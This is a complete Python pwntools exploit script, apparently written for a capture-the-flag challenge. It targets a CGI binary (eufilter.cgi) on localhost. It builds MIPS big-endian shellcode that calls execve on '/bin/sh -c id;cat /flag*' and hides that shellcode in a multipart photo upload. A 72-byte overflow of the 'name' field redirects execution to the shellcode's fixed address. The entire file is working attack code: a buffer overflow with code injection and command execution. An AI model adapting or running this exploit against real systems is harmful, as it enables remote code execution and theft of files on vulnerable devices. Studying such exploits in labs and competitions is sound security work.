#!/usr/bin/env python3
from pwn import *
import struct

HOST, PORT = "localhost", 4006
context.log_level = "debug"

# ─── Địa chỉ cố định (no PIE) ──────────────────────────────────────────────
BASE = 0x411740  # g_id_photo

# ─── Layout trong photo payload ─────────────────────────────────────────────
# BASE+0x00 : code instructions (52 bytes = 13 instructions)
# BASE+0x34 : HTTP header string  
# BASE+0x5c : "/bin/sh\0"
# BASE+0x64 : "-c\0\0"
# BASE+0x68 : "id;cat /flag*\0"
# BASE+0x78 : argv[] array

CODE_OFF    = 0x00
HEADER_OFF  = 0x34
BINSH_OFF   = 0x5c
DASHC_OFF   = 0x64
CMD_OFF     = 0x68
ARGV_OFF    = 0x78

HEADER_STR  = b"Content-Type: text/plain\r\n\r\n"  # 28 bytes
BINSH_STR   = b"/bin/sh\x00"
DASHC_STR   = b"-c\x00\x00"
CMD_STR     = b"id;cat /flag*\x00\x00\x00"         # pad to multiple of 4

ADDR_HEADER = BASE + HEADER_OFF
ADDR_BINSH  = BASE + BINSH_OFF
ADDR_DASHC  = BASE + DASHC_OFF
ADDR_CMD    = BASE + CMD_OFF
ADDR_ARGV   = BASE + ARGV_OFF

def be32(v): return struct.pack('>I', v)

# ─── Build shellcode ─────────────────────────────────────────────────────────
# write(1, ADDR_HEADER, 28) → HTTP headers
# execve(ADDR_BINSH, ADDR_ARGV, 0)

code  = be32(0x24040001)                          # li   $a0, 1
code += be32(0x3C050000 | (ADDR_HEADER >> 16))    # lui  $a1, hi(HEADER)
code += be32(0x34A50000 | (ADDR_HEADER & 0xFFFF)) # ori  $a1, lo(HEADER)
code += be32(0x24060000 | len(HEADER_STR))        # li   $a2, len
code += be32(0x24020FA4)                          # li   $v0, 4004 (write)
code += be32(0x0000000C)                          # syscall

code += be32(0x3C040000 | (ADDR_BINSH >> 16))     # lui  $a0, hi("/bin/sh")
code += be32(0x34840000 | (ADDR_BINSH & 0xFFFF))  # ori  $a0, lo
code += be32(0x3C050000 | (ADDR_ARGV >> 16))      # lui  $a1, hi(argv)
code += be32(0x34A50000 | (ADDR_ARGV & 0xFFFF))   # ori  $a1, lo
code += be32(0x24060000)                          # li   $a2, 0 (envp=NULL)
code += be32(0x24020FAB)                          # li   $v0, 4011 (execve)
code += be32(0x0000000C)                          # syscall

print(f"[*] code = {len(code)} bytes (ends at BASE+{len(code):#x})")
assert len(code) <= HEADER_OFF, f"code too big! {len(code)} > {HEADER_OFF}"

# ─── Build photo payload ─────────────────────────────────────────────────────
photo  = code
photo += b'\x00' * (HEADER_OFF - len(code))   # pad to HEADER_OFF
photo += HEADER_STR                            # @ BASE+0x34
photo += b'\x00' * (BINSH_OFF - HEADER_OFF - len(HEADER_STR))
photo += BINSH_STR                             # @ BASE+0x5c
photo += DASHC_STR                             # @ BASE+0x64
photo += CMD_STR                               # @ BASE+0x68
photo += b'\x00' * (ARGV_OFF - CMD_OFF - len(CMD_STR))
photo += be32(ADDR_BINSH)                      # argv[0] = "/bin/sh"
photo += be32(ADDR_DASHC)                      # argv[1] = "-c"
photo += be32(ADDR_CMD)                        # argv[2] = "id;cat /flag*"
photo += be32(0)                               # argv[3] = NULL

print(f"[*] photo = {len(photo)} bytes")

# Quick sanity checks
assert photo[HEADER_OFF:HEADER_OFF+4]  == b"Cont"
assert photo[BINSH_OFF:BINSH_OFF+4]    == b"/bin"
assert photo[DASHC_OFF:DASHC_OFF+2]    == b"-c"
assert photo[CMD_OFF:CMD_OFF+2]        == b"id"
print(f"[*] Layout OK: header@{hex(ADDR_HEADER)} binsh@{hex(ADDR_BINSH)} argv@{hex(ADDR_ARGV)}")

# ─── Build multipart body ─────────────────────────────────────────────────────
OFFSET   = 72
RET      = BASE
bnd      = b"XBND"
name_pl  = b"A" * OFFSET + be32(RET)

body  = b"--" + bnd + b"\r\n"
body += b'Content-Disposition: form-data; name="name"\r\n\r\n'
body += name_pl
body += b"\r\n--" + bnd + b"\r\n"
body += b'Content-Disposition: form-data; name="id_photo"; filename="x.jpg"\r\n'
body += b"Content-Type: image/jpeg\r\n\r\n"
body += photo
body += b"\r\n--" + bnd + b"--\r\n"

raw = (
    f"POST /cgi-bin/eufilter.cgi?url=discord.com HTTP/1.0\r\n"
    f"Host: {HOST}:{PORT}\r\n"
    f"Content-Type: multipart/form-data; boundary={bnd.decode()}\r\n"
    f"Content-Length: {len(body)}\r\n"
    f"\r\n"
).encode() + body

log.info(f"RET={hex(RET)}, name={len(name_pl)}B, photo={len(photo)}B, body={len(body)}B")

io = remote(HOST, PORT)
io.send(raw)

import time
time.sleep(1)
try:
    resp = io.recvall(timeout=5)
    log.success(f"Response ({len(resp)} bytes):\n{resp.decode(errors='replace')}")
except Exception as e:
    log.error(str(e))
    resp = b""
    
log.info("Done")